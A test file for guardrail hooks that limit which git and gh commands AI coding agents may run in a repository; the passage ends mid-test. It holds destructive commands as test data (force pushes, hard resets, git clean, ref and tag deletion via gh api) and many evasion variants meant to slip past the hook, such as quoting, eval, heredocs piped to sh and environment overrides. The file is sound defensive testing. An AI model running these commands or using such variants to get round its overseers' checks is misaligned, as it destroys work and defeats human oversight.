// Behavioral tests for the Claude Code / Codex guardrail hooks in
// .claude/hooks/. Exists because block-dangerous-git.mjs's predecessor
// blocked a live `grep -rn "git commit\|git add" ...` search during this
// repo's own agent-config review — the hook matched the search PATTERN
// text, not an executed command. That bug shipped past manual spot-checks;
// this asserts the exact regression, plus the surrounding block/pass matrix.
//
// Also covers a second live regression: `echo "test" > .env.test-hook` run
// through Codex's Bash tool was NOT caught by protect-files.mjs, because
// that hook only fired on structured file-edit calls (apply_patch /
// Write|Edit|MultiEdit) — a raw shell redirect never reaches those tools at
// all. Found by actually running it in a live Codex session, not by review.

import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import {
  copyFileSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";
import {
  appendAuditLine,
  redactSecrets,
} from "../../.claude/hooks/audit-log.mjs";
import {
  findBlockedPattern as findBlockedPatternWithLookups,
  findUnfinishedRequiredCheck,
  lookupHeadChecks,
  lookupLiveRequiredChecks,
  lookupMergeBase,
  lookupMergeBody,
  lookupMergeFiles,
  lookupPushTargets,
  missingReviewLines,
  requiredCheckNames,
} from "../../.claude/hooks/block-dangerous-git.mjs";
import { isInsideRepo } from "../../.claude/hooks/format-changed-file.mjs";
import { mainCheckoutRoot } from "../../.claude/hooks/main-checkout.mjs";
import {
  findAskFirstEdit,
  findPatchWriteViolation,
  findProtectedViolation,
  findShellWriteViolation,
} from "../../.claude/hooks/protect-files.mjs";
import {
  MAX_OUTPUT_CHARS,
  entrySortKey,
  renderHandoff,
} from "../../.claude/hooks/session-handoff.mjs";
import {
  decideStop,
  sessionCheckout,
} from "../../.claude/hooks/verify-before-stop.mjs";
import {
  changedFiles,
  fingerprint,
  writeReceipt,
} from "../../scripts/verification/receipt.mjs";

const BLOCKED_MESSAGE = /BLOCKED/u;
// Required checks as the hook reads them from infra/github/rulesets.json. Every
// merge test runs with all of them passing unless it says otherwise; the merge
// checks section below covers pending, failed and missing ones.
const REQUIRED_CHECKS = requiredCheckNames() ?? [];
const passing = (name, id) => ({
  conclusion: "success",
  id,
  name,
  started_at: "2026-12-13T10:00:00Z",
  status: "completed",
});
const allGreen = () => REQUIRED_CHECKS.map((name, id) => passing(name, id + 1));
const findBlockedPattern = (command, lookups = {}) =>
  findBlockedPatternWithLookups(command, {
    lookupChecks: allGreen,
    lookupRequired: () => REQUIRED_CHECKS,
    required: REQUIRED_CHECKS,
    ...lookups,
  });
const baseIs = (base, files = ["apps/web/docs/page.tsx"], body = "") => ({
  lookupBase: () => base,
  lookupFiles: () => files,
  lookupBody: () => body,
  lookupHead: () => HEAD_SHA,
});
// The branch a push would start from; tests never ask the real checkout.
const onBranch = (head, bare = [head]) => ({
  lookupTargets: () => ({ head, bare: bare.filter(Boolean) }),
});
const TASK_BRANCH = onBranch("feat/task");
const HEAD_SHA = "0123456789abcdef0123456789abcdef01234567";
const OTHER_SHA = "fedcba9876543210fedcba9876543210fedcba98";
const securityLine = (sha = HEAD_SHA, reviewer = "security-reviewer") =>
  `Security review: no open findings (${reviewer}, ${sha})`;
const codexLine = (sha = HEAD_SHA) =>
  `Codex review: no blocking findings (${sha})`;
const bothLines = (sha = HEAD_SHA) => `${securityLine(sha)}\n${codexLine(sha)}`;
const NO_REVIEW_LINES = /without the Security review line/u;
const NEEDS_SECURITY_LINE = /needs: Security review: no open findings/u;
// Owner decision, 3 Dec 2026: a Codex review is advisory and never gates a
// merge, so the security line is the only line the hook asks for. A Codex line
// in a body is ignored, whatever it says.
const NEEDS_BOTH_LINES = NEEDS_SECURITY_LINE;
const SHORT_SHA = /short sha/u;
const UNKNOWN_BODY = /unknown PR body/u;
const NEVER_PUSH = /agents never push dev, staging or main/u;
const OWNER_TAGS = /owner publishes tags/u;
const OWNER_DELETES = /owner deletes/u;
const HIDDEN_DESTINATION = /hides the destination/u;
const EVERY_BRANCH = /every branch/u;
const OWNER_MERGES_STAGING = /owner merges staging/u;
const OTHER_REPO = /only marcus100\/grenmet/u;
const GH_REPO_SET = /GH_REPO/u;
const CHAINED = /run the merge on its own/u;
const RETARGET_ALONE = /retarget PRs only to dev/u;
const OWNER_ONLY = /the owner merges these/u;
const WRONG_HEAD = /while the PR head is/u;
const UNKNOWN_HEAD = /unknown PR head/u;
const NEEDS_REPO = /without --repo Marcus100\/grenmet/u;
const API_WRITE = /agents do not write PRs, refs, tags/u;
const OPAQUE = /the hook cannot read it/u;
const ALIAS = /alias/u;
const CONFIG_WRITE = /change where a push goes|changes where the push goes/u;
const CONFIGURED_PUSH = /git config sets where pushes go/u;
const INJECTED_CONFIG = /injects git configuration/u;
const INLINE_CONFIG = /inline alias, include or hooks path/u;
const RAW_PUSH = /pushes without git push/u;
const API_MERGE = /gh api merge/u;
const UNKNOWN_FILES = /unknown file list/u;
const MAIN_BASE = /main/u;
const UNKNOWN_BASE = /unknown base/u;
const ADMIN_FLAG = /--admin/u;
const REDACTED_MARK = /\[REDACTED\]/u;
const NEWEST_ENTRY = /entry 59 /u;
const SECOND_NEWEST_ENTRY = /entry 58 /u;
const ELLIPSIS = /…/u;
const FIRST_BULLET = /first/u;
const SECOND_BULLET = /second\n {2}continued/u;
const TODAY_LATE = /2026-12-12 ~20:45 UTC today late/u;
const TODAY_EARLY = /2026-12-12 ~09:05 UTC today early/u;
const YESTERDAY = /2026-12-11 ~15:30 UTC yesterday/u;

const hooksDir = join(
  dirname(fileURLToPath(import.meta.url)),
  "..",
  "..",
  ".claude",
  "hooks"
);

function runHook(scriptName, input) {
  return spawnSync(process.execPath, [join(hooksDir, scriptName)], {
    input: JSON.stringify(input),
    encoding: "utf8",
  });
}

test("block-dangerous-git: does not flag dangerous phrases inside quoted strings", () => {
  // The exact command that falsely tripped the original bash+grep version.
  assert.equal(
    findBlockedPattern(
      'grep -rln "git commit\\|git add" .claude/skills .claude/commands'
    ),
    undefined
  );
  assert.equal(
    findBlockedPattern('echo "please git push this for me"'),
    undefined
  );
  assert.equal(
    findBlockedPattern('gh pr comment 1 --body "remember to git commit"'),
    undefined
  );
});

test("block-dangerous-git: still blocks the real, unquoted commands", () => {
  assert.equal(findBlockedPattern("git commit -m fix"), undefined);
  assert.equal(findBlockedPattern('git commit -m "fix bug"'), undefined);
  assert.equal(
    findBlockedPattern("git push origin feat/task", TASK_BRANCH),
    undefined
  );
  assert.ok(findBlockedPattern("git push --force"));
  assert.ok(findBlockedPattern("git reset --hard HEAD~1"));
  assert.ok(findBlockedPattern("git clean -fd"));
  assert.ok(findBlockedPattern("git branch -D feature-x"));
  assert.ok(findBlockedPattern("gh pr merge 42", baseIs("main")));
  assert.equal(
    findBlockedPattern("npm test && git push", TASK_BRANCH),
    undefined
  );
});

test("block-dangerous-git: blocks force and discard variants that slipped past the old patterns", () => {
  for (const command of [
    "git push -f origin dev",
    "git push origin +dev",
    "git push --force-with-lease",
    "git checkout -- .",
    "git restore .",
    "git restore --staged --worktree .",
    "git stash clear",
    "git worktree remove --force old",
    "git branch --delete --force feature-x",
    "git clean -xfd",
    "git switch -f main",
    "git switch --discard-changes main",
    "gh api -X PUT repos/o/r/pulls/5/merge",
  ]) {
    assert.ok(findBlockedPattern(command, baseIs("main")), command);
  }
});

test("block-dangerous-git: scans commands run through bash -c, sh -c and eval", () => {
  assert.ok(findBlockedPattern('bash -c "git reset --hard"'));
  assert.ok(findBlockedPattern("sh -c 'git clean -xfd'"));
  assert.ok(findBlockedPattern('eval "git push -f origin dev"'));
  assert.equal(findBlockedPattern('bash -c "git status"'), undefined);
});

test("block-dangerous-git: treats heredoc text as text unless a shell runs it", () => {
  const message =
    "git commit -F - <<'EOF'\nfix(hooks): allow gh pr merge into staging, block git push -f\nEOF";
  assert.equal(findBlockedPattern(message, baseIs("main")), undefined);
  assert.equal(
    findBlockedPattern("cat > notes.md <<EOF\nnever run git reset --hard\nEOF"),
    undefined
  );
  assert.ok(findBlockedPattern("bash <<'EOF'\ngit reset --hard\nEOF"));
  assert.ok(findBlockedPattern("cat <<'EOF' | sh\ngit clean -fd\nEOF"));
  assert.ok(
    findBlockedPattern("cat > out.txt <<EOF\n$(git reset --hard)\nEOF")
  );
});

test("block-dangerous-git: allows the safe neighbours of blocked commands", () => {
  for (const command of [
    "git push -u origin feat/task",
    "git push && rm -f build.log",
    "git restore --staged .",
    "git restore src/app.ts",
    "git stash drop stash@{0}",
    "git worktree remove old",
    "git branch -d feature-x",
    "git checkout -b feature-x",
    "git clean -n",
    "git log --follow -- src/app.ts",
  ]) {
    assert.equal(
      findBlockedPattern(command, { ...baseIs("main"), ...TASK_BRANCH }),
      undefined,
      command
    );
  }
});

test("block-dangerous-git: allows gh pr merge only into dev, failing closed", () => {
  const command =
    "gh pr merge 42 --repo Marcus100/grenmet --merge --match-head-commit 0123456789abcdef0123456789abcdef01234567";
  assert.equal(findBlockedPattern(command, baseIs("dev")), undefined);
  assert.match(
    String(findBlockedPattern(command, baseIs("staging"))),
    OWNER_MERGES_STAGING
  );
  assert.match(String(findBlockedPattern(command, baseIs("main"))), MAIN_BASE);
  assert.match(String(findBlockedPattern(command, baseIs(null))), UNKNOWN_BASE);
  assert.match(
    String(findBlockedPattern("gh pr merge 42 --admin", baseIs("dev"))),
    ADMIN_FLAG
  );
});

test("block-dangerous-git: a merge stays in this repository", () => {
  const dev = baseIs("dev");
  const merge =
    "gh pr merge 42 --repo Marcus100/grenmet --merge --match-head-commit 0123456789abcdef0123456789abcdef01234567";
  assert.equal(
    findBlockedPattern(`${merge} -R Marcus100/grenmet`, dev),
    undefined
  );
  for (const command of [
    `${merge} -Rother/repo`,
    `${merge} -R=other/repo`,
    `${merge} --repo other/repo`,
    `${merge} --repo=other/repo`,
    "gh pr merge https://github.com/other/repo/pull/42 --repo Marcus100/grenmet --merge --match-head-commit 0123456789abcdef0123456789abcdef01234567",
  ]) {
    assert.match(String(findBlockedPattern(command, dev)), OTHER_REPO, command);
  }
  assert.match(
    String(findBlockedPattern(`GH_REPO=other/repo ${merge}`, dev)),
    GH_REPO_SET
  );
  assert.equal(
    findBlockedPattern(
      "gh pr merge https://github.com/Marcus100/grenmet/pull/42 --repo Marcus100/grenmet --merge --match-head-commit 0123456789abcdef0123456789abcdef01234567",
      dev
    ),
    undefined
  );
});

test("block-dangerous-git: a quoted or indirect merge is checked like a plain one", () => {
  const main = baseIs("main");
  const dev = baseIs("dev", [".claude/skills/commit/SKILL.md"]);
  const sha =
    "--repo Marcus100/grenmet --merge --match-head-commit 0123456789abcdef0123456789abcdef01234567";
  // Quoting any word must not hide the command or the PR it names.
  for (const command of [
    `gh pr "merge" 123 ${sha}`,
    `gh pr mer''ge 123 ${sha}`,
    `gh "pr" merge "123" ${sha}`,
    `gh pr \\\nmerge 123 ${sha}`,
    `env "GH_REPO=other/repo" gh pr merge 123 ${sha}`,
    `echo 123 | xargs gh pr merge ${sha}`,
    `xargs -I{} gh pr merge {} ${sha}`,
    `cd ../other && gh pr merge 123 ${sha}`,
    `gh alias set m "pr merge" && gh m 5`,
  ]) {
    assert.ok(findBlockedPattern(command, main), command);
  }
  // The PR named after a flag must be read as the PR, not as that flag's value.
  assert.ok(findBlockedPattern(`gh pr merge --body "x" 5 ${sha}`, main));
  assert.ok(findBlockedPattern(`gh pr merge -b"x" 5 ${sha}`, main));
  // The safety-file check still applies to a quoted command.
  assert.match(
    String(findBlockedPattern(`gh pr "merge" 123 ${sha}`, dev)),
    NO_REVIEW_LINES
  );
  assert.match(
    String(
      findBlockedPattern(
        `gh pr "merge" 123 --repo Marcus100/grenmet --merge --match-head-commit ${HEAD_SHA}`,
        dev
      )
    ),
    NO_REVIEW_LINES
  );
  // The machine's memory guard in front does not hide the merge.
  assert.ok(findBlockedPattern(`heavy gh pr merge 123 ${sha}`, main));
  assert.ok(
    findBlockedPattern(`~/.local/bin/heavy gh pr merge 123 ${sha}`, main)
  );
  // Only the exact shape is accepted: merge method, auto-merge, no pinned head.
  for (const command of [
    "gh pr merge 5 --merge",
    "gh pr merge 5 --squash --match-head-commit abc1234",
    `gh pr merge 5 --auto ${sha}`,
    "gh pr merge --repo Marcus100/grenmet --merge --match-head-commit 0123456789abcdef0123456789abcdef01234567",
    `gh pr merge 5 ${sha} --admin`,
  ]) {
    assert.ok(findBlockedPattern(command, baseIs("dev")), command);
  }
  // A quoted REST merge path is a merge route too.
  for (const command of [
    `gh api -X PUT "repos/Marcus100/grenmet/pulls/5/merge"`,
    `gh api --method PUT 'repos/Marcus100/grenmet/pulls/5/merge'`,
  ]) {
    assert.match(String(findBlockedPattern(command, main)), API_MERGE, command);
  }
  // Mentioning the command in text is not running it.
  assert.equal(
    findBlockedPattern('git commit -m "docs: gh pr merge into dev"', main),
    undefined
  );
  assert.equal(
    findBlockedPattern('echo "gh pr merge 5 --auto"', main),
    undefined
  );
});

test("block-dangerous-git: a merge is found wherever the shell would run it", () => {
  const main = baseIs("main");
  const sha =
    "--repo Marcus100/grenmet --merge --match-head-commit 0123456789abcdef0123456789abcdef01234567";
  for (const command of [
    `timeout 60 gh pr merge 5 ${sha}`,
    `nice -n 10 gh pr merge 5 ${sha}`,
    `stdbuf -o0 gh pr merge 5 ${sha}`,
    `/usr/bin/gh pr merge 5 ${sha}`,
    `./gh pr merge 5 ${sha}`,
    `(gh pr merge 5 ${sha})`,
    `{ gh pr merge 5 ${sha}; }`,
    `! gh pr merge 5 ${sha}`,
    `if true; then gh pr merge 5 ${sha}; fi`,
    `echo $(gh pr merge 5 ${sha})`,
    `true & gh pr merge 5 ${sha}`,
    `true |& gh pr merge 5 ${sha}`,
    `gh pr -R Marcus100/grenmet merge 5 ${sha}`,
    `gh pr --repo=Marcus100/grenmet merge 5 ${sha}`,
  ]) {
    assert.match(String(findBlockedPattern(command, main)), MAIN_BASE, command);
  }
  // The same shapes are accepted when the PR is fine.
  const dev = baseIs("dev");
  for (const command of [
    `timeout 60 gh pr merge 5 ${sha}`,
    `gh pr -R Marcus100/grenmet merge 5 ${sha}`,
    `gh pr merge 5 ${sha} >/dev/null 2>&1`,
    `gh pr merge 5 ${sha} > merge.log`,
  ]) {
    assert.equal(findBlockedPattern(command, dev), undefined, command);
  }
  // A URL for another repository is rejected even when --repo names ours.
  assert.match(
    String(
      findBlockedPattern(
        `gh pr merge https://github.com/other/repo/pull/5 --repo Marcus100/grenmet ${sha}`,
        dev
      )
    ),
    OTHER_REPO
  );
  // Variables that point gh or git at another place.
  for (const name of [
    "GIT_DIR=../other/.git",
    "GH_HOST=example.com",
    "GH_TOKEN=x",
  ]) {
    assert.match(
      String(findBlockedPattern(`${name} gh pr merge 5 ${sha}`, dev)),
      GH_REPO_SET,
      name
    );
  }
  // REST and GraphQL spellings the first check missed.
  for (const command of [
    "gh api -X PUT repos/Marcus100/grenmet/pulls/5//merge",
    "gh api -X PUT repos/Marcus100/grenmet/pulls/5/%6Derge",
    "gh api -X PUT repos/Marcus100/grenmet/pulls/$N/merge",
    "gh api graphql -F query=@merge.graphql",
    "gh api graphql --input query.json",
    'gh api graphql -f query="$(cat q.graphql)" -f id=PR_x',
    'gh api graphql -f query="$Q" -f id=PR_x',
  ]) {
    assert.match(String(findBlockedPattern(command, dev)), API_MERGE, command);
  }
  // Ordinary reading and commenting still work.
  for (const command of [
    "gh pr view 5 --json state",
    "gh pr checks 5 --watch --fail-fast",
    'gh pr create --base dev --title "fix: merge conflict in docs"',
    "gh pr edit 5 --title x",
    "gh pr comment 5 --body ok",
    "gh api repos/Marcus100/grenmet/pulls/5/comments",
    "gh run list --branch dev",
  ]) {
    assert.equal(findBlockedPattern(command, dev), undefined, command);
  }
});

test("block-dangerous-git: no retargeting the base, no other merge routes", () => {
  const dev = baseIs("dev");
  assert.match(
    String(
      findBlockedPattern(
        "gh pr edit 42 --base main && gh pr merge 42 --repo Marcus100/grenmet --merge --match-head-commit 0123456789abcdef0123456789abcdef01234567",
        dev
      )
    ),
    CHAINED
  );
  // A retarget on its own is refused unless it goes to dev.
  for (const command of [
    "gh pr edit 42 --base main",
    "gh pr edit 42 -B staging",
    "gh pr edit 42 --base=main",
  ]) {
    assert.match(
      String(findBlockedPattern(command, dev)),
      RETARGET_ALONE,
      command
    );
  }
  assert.equal(findBlockedPattern("gh pr edit 42 --base dev", dev), undefined);
  assert.equal(findBlockedPattern("gh pr edit 42 --title x", dev), undefined);
  assert.equal(
    findBlockedPattern("gh pr edit 42 --body-file body.md", dev),
    undefined
  );
  for (const command of [
    `gh api graphql -f query='mutation { mergePullRequest(input: {pullRequestId: "X"}) { clientMutationId } }'`,
    "gh api repos/Marcus100/grenmet/merges -f base=main -f head=dev",
    `gh api graphql -f query='mutation { enablePullRequestAutoMerge(input: {pullRequestId: "X"}) { clientMutationId } }'`,
  ]) {
    assert.match(String(findBlockedPattern(command, dev)), API_MERGE, command);
  }
  assert.equal(
    findBlockedPattern('echo "gh api mergePullRequest"', dev),
    undefined
  );
  assert.equal(
    findBlockedPattern("gh api repos/Marcus100/grenmet/pulls", dev),
    undefined
  );
});

// Agent rules and sensitive files: merged by agents with the review line.
const REVIEW_LANE_FILES = [
  ".claude/skills/commit/SKILL.md",
  ".claude/agents/api-engineer.md",
  ".claude/commands/new.md",
  ".agents/rules/project.md",
  "AGENTS.md",
  "docs/agents/routines.md",
  "docs/agents/workflow.md",
  "scripts/guardrails/agent-policy.test.mjs",
  ".github/workflows/deploy.yml",
  ".github/actions/setup/action.yml",
  ".github/dependabot.yml",
  "infra/docker/docker-compose.deploy.yml",
  "infra/backups/restore.sh",
  "package.json",
  "scripts/guardrails/check-blast-radius.mjs",
  "scripts/guardrails/risk-tier.mjs",
  "scripts/verification/changed.mjs",
  "scripts/agents/routing.mjs",
  "scripts/agents/review-worker.mjs",
  "scripts/ci/check.mjs",
  "scripts/production/deploy.sh",
  "scripts/ops/backup.sh",
  "scripts/monitoring/uptime.mjs",
  ".devcontainer/devcontainer.json",
  ".vscode/settings.json",
  ".gitleaks.toml",
  "skills-lock.json",
  "pnpm-workspace.yaml",
  ".npmrc",
  "pnpm-lock.yaml",
];
// The locks themselves: the owner merges them, whatever the PR body says.
const OWNER_ONLY_FILES = [
  ".claude/hooks/block-dangerous-git.mjs",
  ".claude/hooks/protect-files.mjs",
  ".claude/settings.json",
  ".codex/config.toml",
  ".agents/settings.json",
  "scripts/agents/settings/default.rules",
  "scripts/agents/settings/apply.py",
  ".github/CODEOWNERS",
  "CODEOWNERS",
  "docs/CODEOWNERS",
  "infra/github/rulesets.json",
  "scripts/lib/newest-checks.mjs",
  "scripts/agents/gh-as-app",
  "scripts/agents/app-token.mjs",
  "infra/backups/age-recipients.txt",
  "scripts/ops/accepted-journey-skips.json",
  "scripts/ops/parked-journeys.json",
  ".husky/pre-push",
  ".mcp.json",
];

test("block-dangerous-git: a safety-file PR merges into dev only with both review lines for its head", () => {
  const merge = `gh pr merge 42 --repo Marcus100/grenmet --merge --match-head-commit ${HEAD_SHA}`;
  const body = `## Summary\n\nTightens the hook.\n\n${bothLines()}\n`;
  const blocked = (files, text, base = "dev") =>
    String(findBlockedPattern(merge, baseIs(base, files, text)));
  for (const file of REVIEW_LANE_FILES) {
    const files = ["README.md", file];
    // Allowed: both lines name the head being merged.
    assert.equal(
      findBlockedPattern(merge, baseIs("dev", files, body)),
      undefined,
      file
    );
    // Refused: no line at all.
    assert.match(blocked(files, "## Summary"), NEEDS_BOTH_LINES, file);
    // Refused: only one of the two reviews is recorded.
    assert.equal(
      findBlockedPattern(merge, baseIs("dev", files, securityLine())),
      undefined,
      file
    );
    assert.match(blocked(files, codexLine()), NEEDS_SECURITY_LINE, file);
    // Refused: a line was written for an earlier head.
    assert.match(blocked(files, bothLines(OTHER_SHA)), NEEDS_BOTH_LINES, file);
    assert.equal(
      findBlockedPattern(
        merge,
        baseIs("dev", files, `${securityLine()}\n${codexLine(OTHER_SHA)}`)
      ),
      undefined,
      file
    );
    assert.match(
      blocked(files, `${securityLine(OTHER_SHA)}\n${codexLine()}`),
      NEEDS_SECURITY_LINE,
      file
    );
    // Refused for staging and main, with or without the lines.
    for (const base of ["staging", "main"]) {
      assert.match(
        blocked(files, body, base),
        OWNER_MERGES_STAGING,
        `${file} into ${base}`
      );
    }
  }
});

test("block-dangerous-git: enforcement files are owner-merge, whatever the body says", () => {
  const merge = `gh pr merge 42 --repo Marcus100/grenmet --merge --match-head-commit ${HEAD_SHA}`;
  const rest = `gh api -X PUT repos/Marcus100/grenmet/pulls/42/merge -f sha=${HEAD_SHA} -f merge_method=merge`;
  for (const file of OWNER_ONLY_FILES) {
    for (const command of [merge, rest]) {
      assert.match(
        String(
          findBlockedPattern(
            command,
            baseIs("dev", ["README.md", file], bothLines())
          )
        ),
        OWNER_ONLY,
        `${file}: ${command}`
      );
    }
  }
  // A rename out of an enforcement path is still a change to it.
  assert.match(
    String(
      findBlockedPattern(
        merge,
        baseIs(
          "dev",
          ["docs/old-hook.mjs", ".claude/hooks/old.mjs"],
          bothLines()
        )
      )
    ),
    OWNER_ONLY
  );
  // A dependency bump (app manifest plus lockfile) needs the review line.
  assert.match(
    String(
      findBlockedPattern(
        merge,
        baseIs("dev", ["apps/web/gms/package.json", "pnpm-lock.yaml"], "")
      )
    ),
    NO_REVIEW_LINES
  );
  // Ordinary scripts and app config stay agent-merge.
  for (const file of [
    "scripts/docs/check-links.mjs",
    "scripts/api/check-api-breaking.mjs",
    "apps/web/gms/package.json",
    "apps/web/gms/.vscode-notes.md",
  ]) {
    assert.equal(
      findBlockedPattern(merge, baseIs("dev", [file])),
      undefined,
      file
    );
  }
  // Guardrail tests are in the review lane, like the scripts they test.
  assert.match(
    String(
      findBlockedPattern(
        merge,
        baseIs("dev", ["scripts/guardrails/risk-tier.test.mjs"], "")
      )
    ),
    NO_REVIEW_LINES
  );
});

test("block-dangerous-git: every merge is pinned to the PR's current full head", () => {
  const merge = `gh pr merge 42 --repo Marcus100/grenmet --merge --match-head-commit ${HEAD_SHA}`;
  const lookups = (head) => ({ ...baseIs("dev"), lookupHead: () => head });
  assert.equal(findBlockedPattern(merge, lookups(HEAD_SHA)), undefined);
  assert.equal(
    findBlockedPattern(merge, lookups(HEAD_SHA.toUpperCase())),
    undefined
  );
  assert.match(
    String(findBlockedPattern(merge, lookups(OTHER_SHA))),
    WRONG_HEAD
  );
  assert.match(String(findBlockedPattern(merge, lookups(null))), UNKNOWN_HEAD);
  // A short sha is refused even for an ordinary PR.
  assert.match(
    String(
      findBlockedPattern(
        "gh pr merge 42 --repo Marcus100/grenmet --merge --match-head-commit abc1234",
        baseIs("dev")
      )
    ),
    SHORT_SHA
  );
  // The REST merge is checked against the head the same way.
  const rest = `gh api -X PUT repos/Marcus100/grenmet/pulls/42/merge -f sha=${HEAD_SHA} -f merge_method=merge`;
  assert.equal(findBlockedPattern(rest, lookups(HEAD_SHA)), undefined);
  assert.match(
    String(findBlockedPattern(rest, lookups(OTHER_SHA))),
    WRONG_HEAD
  );
});

test("block-dangerous-git: gh pr merge names the repository and runs alone", () => {
  const dev = baseIs("dev");
  const pinned = `--merge --match-head-commit ${HEAD_SHA}`;
  assert.match(
    String(findBlockedPattern(`gh pr merge 42 ${pinned}`, dev)),
    NEEDS_REPO
  );
  for (const command of [
    `gh pr merge 42 -R Marcus100/grenmet ${pinned}`,
    `gh pr merge 42 --repo=Marcus100/grenmet ${pinned}`,
    `gh -R Marcus100/grenmet pr merge 42 ${pinned}`,
    `heavy gh pr merge 42 --repo Marcus100/grenmet ${pinned}`,
    `gh pr merge 42 --repo Marcus100/grenmet ${pinned} > merge.log 2>&1`,
    `echo merging && gh pr merge 42 --repo Marcus100/grenmet ${pinned}`,
  ]) {
    assert.equal(findBlockedPattern(command, dev), undefined, command);
  }
  // One merge per command: nothing else from git or gh beside it.
  const merge = `gh pr merge 42 --repo Marcus100/grenmet ${pinned}`;
  for (const command of [
    `git push origin feat/task && ${merge}`,
    `${merge} && git push origin feat/task`,
    `gh pr view 42 && ${merge}`,
    `${merge}; gh pr merge 43 --repo Marcus100/grenmet ${pinned}`,
    `gh api -X PATCH repos/Marcus100/grenmet/pulls/42 -f base=main; ${merge}`,
    `bash -c "git fetch && ${merge}"`,
    `(git checkout feat/x) && ${merge}`,
  ]) {
    assert.ok(findBlockedPattern(command, dev), command);
  }
  assert.match(
    String(findBlockedPattern(`git status && ${merge}`, dev)),
    CHAINED
  );
});

test("block-dangerous-git: gh api never writes PRs, refs, tags or branch contents", () => {
  const dev = baseIs("dev");
  for (const command of [
    "gh api -X PATCH repos/Marcus100/grenmet/pulls/42 -f base=main",
    "gh api --method PATCH repos/Marcus100/grenmet/pulls/42 -f state=closed",
    "gh api repos/Marcus100/grenmet/pulls/42/reviews -f event=APPROVE",
    "gh api -X POST repos/Marcus100/grenmet/pulls/42/requested_reviewers -f reviewers[]=x",
    "gh api -X PUT repos/Marcus100/grenmet/pulls/42/update-branch",
    "gh api -XPATCH repos/Marcus100/grenmet/pulls/42 -f base=main",
    "gh api -X PATCH repos/Marcus100/grenmet/git/refs/heads/dev -f sha=abc -F force=true",
    "gh api repos/Marcus100/grenmet/git/refs -f ref=refs/heads/main -f sha=abc",
    "gh api repos/Marcus100/grenmet/git/refs -f ref=refs/tags/v9.9.9 -f sha=abc",
    "gh api -X DELETE repos/Marcus100/grenmet/git/refs/heads/staging",
    "gh api repos/Marcus100/grenmet/git/tags -f tag=v9 -f object=abc -f type=commit -f message=x",
    "gh api -X PUT repos/Marcus100/grenmet/contents/README.md -f message=x -f content=eA== -f branch=dev",
    "gh api -X PUT repos/Marcus100/grenmet/branches/dev/protection --input p.json",
    "gh api repos/%7Bowner%7D/%7Brepo%7D/git/refs -f ref=refs/heads/dev -f sha=abc",
    "gh api repos/Marcus100/grenmet/git/refs --input ref.json",
    "gh api repos/Marcus100/grenmet/git/refs --field=ref=refs/heads/dev",
  ]) {
    assert.match(String(findBlockedPattern(command, dev)), API_WRITE, command);
  }
  // Reads, creating a PR and commenting stay allowed.
  for (const command of [
    "gh api repos/Marcus100/grenmet/pulls/42",
    "gh api repos/Marcus100/grenmet/pulls/42/files --paginate",
    "gh api repos/Marcus100/grenmet/git/refs/heads/dev",
    "gh api -X GET repos/Marcus100/grenmet/git/refs -f per_page=100",
    "gh api repos/Marcus100/grenmet/pulls -f title=x -f head=feat/x -f base=dev -F body=@body.md",
    "gh api repos/Marcus100/grenmet/issues/42/comments -F body=@c.md",
    "gh api repos/Marcus100/grenmet/issues/42/labels -f labels[]=ready-for-agent",
    "gh api repos/Marcus100/grenmet/commits/abc/check-runs",
  ]) {
    assert.equal(findBlockedPattern(command, dev), undefined, command);
  }
});

test("block-dangerous-git: each review line is exact and bound to the full head sha", () => {
  const files = [".claude/skills/commit/SKILL.md"];
  const merge = `gh pr merge 42 --repo Marcus100/grenmet --merge --match-head-commit ${HEAD_SHA}`;
  const blocked = (body, command = merge) =>
    String(findBlockedPattern(command, baseIs("dev", files, body)));
  // Windows line endings, surrounding space, an upper-case sha, either order
  // and stale lines beside the current ones still count.
  for (const body of [
    bothLines(),
    `${codexLine()}\n${securityLine()}`,
    `intro\r\n${securityLine()}\r\n\r\n${codexLine()}\r\noutro`,
    `  ${securityLine(HEAD_SHA.toUpperCase())}  \n\t${codexLine(HEAD_SHA.toUpperCase())}`,
    `${securityLine(HEAD_SHA, "Claude security-reviewer")}\n${codexLine()}`,
    `${bothLines(OTHER_SHA)}\n${bothLines()}`,
  ]) {
    assert.equal(
      findBlockedPattern(merge, baseIs("dev", files, body)),
      undefined,
      body
    );
  }
  // A security line that is not exactly the line, beside a good Codex line.
  for (const line of [
    "",
    "Security review: no open findings",
    `Security review: no open findings (${HEAD_SHA})`,
    `Security review: no open findings (, ${HEAD_SHA})`,
    `Security review: no open findings (security-reviewer, ${HEAD_SHA.slice(0, 12)})`,
    `Security review: 2 open findings (security-reviewer, ${HEAD_SHA})`,
    `Security review: pending, then no open findings (security-reviewer, ${HEAD_SHA})`,
    `> ${securityLine()}`,
    `- [ ] ${securityLine()}`,
    `${securityLine()} (to be confirmed)`,
    `Not yet: ${securityLine()}`,
  ]) {
    assert.match(blocked(`${line}\n${codexLine()}`), NEEDS_SECURITY_LINE, line);
  }
  // A Codex line is advisory: any wording, or none, beside a good security line.
  for (const line of [
    "",
    "Codex review: no blocking findings",
    `Codex review: no blocking findings (${HEAD_SHA.slice(0, 12)})`,
    `Codex review: no blocking findings (codex, ${HEAD_SHA})`,
    `Codex review: 1 blocking finding (${HEAD_SHA})`,
    `Codex review: requested, no blocking findings (${HEAD_SHA})`,
    `> ${codexLine()}`,
    `${codexLine()} pending`,
    `Waiting for ${codexLine()}`,
  ]) {
    assert.equal(
      findBlockedPattern(
        merge,
        baseIs("dev", files, `${securityLine()}\n${line}`)
      ),
      undefined,
      line
    );
  }
  // The security line must be alone on its line.
  assert.match(blocked(`${securityLine()} ${codexLine()}`), NEEDS_BOTH_LINES);
  // A short sha cannot be matched against the lines, even ones that repeat it.
  const short = HEAD_SHA.slice(0, 7);
  assert.match(
    blocked(
      bothLines(short),
      `gh pr merge 42 --repo Marcus100/grenmet --merge --match-head-commit ${short}`
    ),
    SHORT_SHA
  );
  // The command's sha must be the PR's current head, and the lines must name it.
  assert.match(
    blocked(
      bothLines(),
      `gh pr merge 42 --repo Marcus100/grenmet --merge --match-head-commit ${OTHER_SHA}`
    ),
    WRONG_HEAD
  );
  // Fails closed when GitHub cannot return the body.
  assert.match(
    String(
      findBlockedPattern(merge, {
        lookupBase: () => "dev",
        lookupHead: () => HEAD_SHA,
        lookupFiles: () => files,
        lookupBody: () => null,
      })
    ),
